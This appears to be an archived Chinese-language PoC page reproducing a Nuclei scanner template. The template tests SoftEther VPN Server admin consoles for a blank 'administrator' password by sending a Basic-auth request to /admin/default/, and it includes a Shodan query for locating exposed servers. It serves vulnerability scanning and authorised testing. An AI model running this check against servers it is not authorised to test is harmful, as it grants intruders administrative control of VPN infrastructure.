---
title: 'softether-vpn-default-login: SoftEther VPN Admin Console - Default Login'
cve: ''
severity: 高危
type: ''
vendor: softether
product: SoftEther VPN
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/softether/softether-vpn-default-login.yaml
biupoc_url: https://poc.biu.life/ti/BxGu4Q-H2Vy1Abum3MluqMCHv3I-x_Yz8vP9wgOb9hF5STGkAXPAug3ZvIYVxD5XwI-IkFnU1mv7DzcI6oIhnyoeEvoloZDgZApd12zEhl0ufVyvQNA
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/softether/softether-vpn-default-login.yaml
- https://s4e.io/tools/softether-vpn-default-login-scanner
- https://www.softether.org/4-docs/1-manual/3._SoftEther_VPN_Server_Manual/3.3_VPN_Server_Administration
- https://www.softether.org/4-docs/1-manual/7._Installing_SoftEther_VPN_Server/7.4_Initial_Configurations
- https://www.vpnusers.com/viewtopic.php?t=4115
- https://www.linuxbabe.com/ubuntu/set-up-softether-vpn-server
- https://www.softether.org/
---

# softether-vpn-default-login: SoftEther VPN Admin Console - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BxGu4Q-H2Vy1Abum3MluqMCHv3I-x_Yz8vP9wgOb9hF5STGkAXPAug3ZvIYVxD5XwI-IkFnU1mv7DzcI6oIhnyoeEvoloZDgZApd12zEhl0ufVyvQNA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：SoftEther VPN
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The administrative password for the SoftEther VPN Server is blank.

## PoC

```yaml
id: softether-vpn-default-login

info:
  name: SoftEther VPN Admin Console - Default Login
  author: bhutch
  severity: high
  description: |
    The administrative password for the SoftEther VPN Server is blank.
  reference:
    - https://www.softether.org/4-docs/1-manual/3._SoftEther_VPN_Server_Manual/3.3_VPN_Server_Administration#Administration_Authority_for_the_Entire_SoftEther_VPN_Server
  classification:
    cpe: cpe:2.3:a:softether:vpn:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: softether
    product: vpn
    shodan-query: title:"SoftEther VPN Server"
  tags: misconfig,vpn,softether,default-login,vuln

http:
  - raw:
      - |
        GET /admin/default/ HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}

    attack: pitchfork
    payloads:
      username:
        - administrator
      password:
        - null

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'Create new Virtual Hub'
          - 'Toggle navigation'
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100990e59c318854eee3312b27b572e38b5f12402244f5e0e33f55bd53fd5baff4e022100a2e7965f543fafda2da3a9b42e44794d900ffa72770cdce6ad48022eaeb4b0bf:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_softether-vpn-default-login-softether-vpn-admin-console-default-login.yaml`](../../pocs/2025/2025_softether-vpn-default-login-softether-vpn-admin-console-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/softether/softether-vpn-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/softether/softether-vpn-default-login.yaml
- https://s4e.io/tools/softether-vpn-default-login-scanner
- https://www.softether.org/4-docs/1-manual/3._SoftEther_VPN_Server_Manual/3.3_VPN_Server_Administration
- https://www.softether.org/4-docs/1-manual/7._Installing_SoftEther_VPN_Server/7.4_Initial_Configurations
- https://www.vpnusers.com/viewtopic.php?t=4115
- https://www.linuxbabe.com/ubuntu/set-up-softether-vpn-server
- https://www.softether.org/
